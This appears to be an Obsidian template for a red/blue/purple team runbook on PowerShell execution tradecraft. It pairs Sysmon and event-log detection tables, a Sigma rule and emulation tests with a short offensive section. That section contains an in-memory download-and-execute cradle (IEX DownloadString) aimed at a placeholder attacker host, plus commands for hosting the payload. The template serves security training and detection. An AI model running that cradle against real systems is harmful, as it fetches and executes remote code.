---
title: "<% tp.file.title %>"
aliases:
  - "<% tp.file.title %>"
tags:
  - offensive-security/vector
  - red-team/exploitation
  - blue-team/detection
  - purple-team/validation
  - mitre/<% tp.system.prompt("Enter MITRE ATT&CK ID (e.g. t1059.001):", "t1059") %>
color: "#ff0055"
icon: "⚡"
flame: "burning-red-inferno"
date_created: <% tp.file.creation_date("YYYY-MM-DD") %>
last_modified: <% tp.file.creation_date("YYYY-MM-DD") %>
status: Tactical Operations Dossier
classification: RESTRICTED // RED_TEAM_LEAD // PURPLE_OPS
cvss_score: 8.8
summary: "Dual-lens red team weaponization and blue/purple team forensic detection runbook covering execution tradecraft, memory injection, and Sysmon/Sigma defense telemetry."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    [[Offensive Security|Offensive Security]] / <span style="color: #ff0055; font-weight: bold;"><% tp.file.title %></span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">[RED_TEAM: ATTACK_OPS]</span>
    <span style="color: #00f0ff; font-weight: 700;">[BLUE_TEAM: TELEMETRY_DEFENSE]</span>
    <span style="color: #b026ff; font-weight: 700;">[PURPLE_TEAM: VALIDATION]</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #ff0055; background: linear-gradient(180deg, rgba(255, 0, 85, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #ff0055;">[OPERATIONAL_RUNBOOK // DUAL_LENS_SPEC v6.0]</span>
    <span class="mission-clearance" style="color: #00ff66; border-color: rgba(0, 255, 102, 0.4);">CLEARANCE: RED_TEAM_LEAD // PURPLE_ANALYST</span>
  </div>
  <h1 class="mission-title"><span class="accent-crimson" style="color: #ff0055;"><% tp.file.title %></span> // <span class="accent-cyan">WEAPONIZATION & DEFENSE</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Dual-lens operational dossier detailing adversary execution tradecraft, living-off-the-land techniques, and memory-only staging on the offensive axis, balanced with kernel telemetry, Sysmon event logging, Sigma detection engineering, and purple team emulation controls on the defensive axis.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">TACTICAL AXIS: <strong style="color: #ff0055;">RED TEAM ATTACK OPS</strong></div>
    <div class="mission-metric">DEFENSE BARRIER: <strong style="color: #00f0ff;">EDR, WDAC, SYSMON</strong></div>
    <div class="mission-metric">PURPLE AUDIT: <strong style="color: #b026ff;">ATOMIC EMULATION VALIDATION</strong></div>
  </div>
</div>

<!-- DUAL TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM OPERATIONS</div>
    <div style="font-size: 11px; color: #8faec5;">Offensive execution, living-off-the-land weaponization, memory-only staging, and EDR circumvention.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE</div>
    <div style="font-size: 11px; color: #8faec5;">Audit telemetry, script block forensics, Sigma detection rules, and adversary emulation verification.</div>
  </div>
</div>

---

# 🔴 SECTION 01: RED TEAM TACTICAL EMULATION & OFFENSIVE EXECUTION

<div class="red-team-section">

## 🎯 Tactical Weaponization & Execution Protocol

### Attack Execution Pipeline (Zero Mermaid)

<div class="tactical-pipeline" style="margin: 18px 0;">
  <div class="pipeline-step" style="border-left: 3px solid #ff0055;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 01 // STAGING</div>
    <div style="font-weight: 700; color: #ff0055; margin-top: 4px;">Payload Preparation</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Generate obfuscated delivery vector.</div>
  </div>
  <div class="pipeline-arrow" style="color: #ff0055; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ffd166;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 02 // DELIVERY</div>
    <div style="font-weight: 700; color: #ffd166; margin-top: 4px;">LOTL Ingress</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Ingest payload over allowed channel.</div>
  </div>
  <div class="pipeline-arrow" style="color: #ffd166; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00f0ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 03 // DETONATION</div>
    <div style="font-weight: 700; color: #00f0ff; margin-top: 4px;">Memory Execution</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Execute payload bypassing disk AV.</div>
  </div>
</div>

### Offensive Code Detonation

> [!code-red] OFFENSIVE_EXECUTION // IN-MEMORY DETONATION CRADLE
> ```powershell
> # Primary offensive weaponization command
> IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.X/payload.ps1')
> ```

> [!code-red] ATTACK_STAGING // LOCAL HOSTING & HASH AUDIT
> ```bash
> # Calculate source binary integrity checksum
> sha256sum payload.exe
> python3 -m http.server 80
> ```

</div>

---

# 🔵 SECTION 02: BLUE & PURPLE TEAM DETECTION, FORENSICS & VERIFICATION

<div class="blue-team-section">

## 🛡️ Telemetry Signatures & Forensic Artifacts

| Telemetry Source | Event ID | Artifact Extracted | Detection Heuristic |
| :--- | :--- | :--- | :--- |
| **Sysmon** | Event ID 1 | `ProcessCreate` | Abnormal child process spawning from native binary |
| **PowerShell Operational** | Event ID 4104 | `ScriptBlock` | Decoded runtime execution containing cradle strings |
| **Windows Security** | Event ID 4688 | `Process Tracking` | Command-line audit capturing execution parameters |

---

## 🛡️ Production Sigma Hunting Rule

> [!code-blue] SIGMA_DETECTION // PRODUCTION HUNTING RULE
> ```yaml
> title: Suspicious Execution Pattern Detected
> id: <% tp.date.now("YYYYMMDD") %>-0001
> status: production
> description: Detects adversary execution tradecraft matching technique profile.
> tags:
>     - attack.execution
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     selection:
>         Image|endswith:
>             - '\powershell.exe'
>             - '\cmd.exe'
>         CommandLine|contains:
>             - 'DownloadString'
>             - 'IEX'
>     condition: selection
> level: high
> ```

---

## 💜 Purple Team Adversary Emulation Matrix

| Emulation ID | Tactic & Technique | Test Command | Expected Detection Signal | Telemetry Audit Log |
| :--- | :--- | :--- | :--- | :--- |
| **ART-<% tp.file.title.replace(/\s+/g, '-').toUpperCase() %>-01** | Offensive Execution | `powershell.exe -c "Write-Host 'Purple Emulation'"` | EDR Process Creation Alert | Sysmon EID 1 |
| **ART-<% tp.file.title.replace(/\s+/g, '-').toUpperCase() %>-02** | Telemetry Audit | `Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational"` | Script Block Heuristic Alert | PowerShell EID 4104 |

</div>

---

## 🔗 Knowledge Graph Neural Connections

* **Parent Operational Domain:** [[01 - Offensive Security]]
* **Central Attack Nexus:** [[01 - Offensive Security/The Codex Neural Hub|The Codex Neural Hub]]
* **Design System Reference:** [[00 - Tactical UI Library/00 - Tactical UI Component Library|00 - Tactical UI Component Library]]
* **Upstream Infiltration Shells:** [[01 - Offensive Security/Types Of Shells|Types Of Shells]] | [[01 - Offensive Security/Initial FootHold|Initial FootHold]]
* **Downstream Escalation:** [[01 - Offensive Security/Privilege Escalation|Privilege Escalation]]

---
## 🔗 Domain Connection
- [[01 - Offensive Security|01 - Offensive Security]]
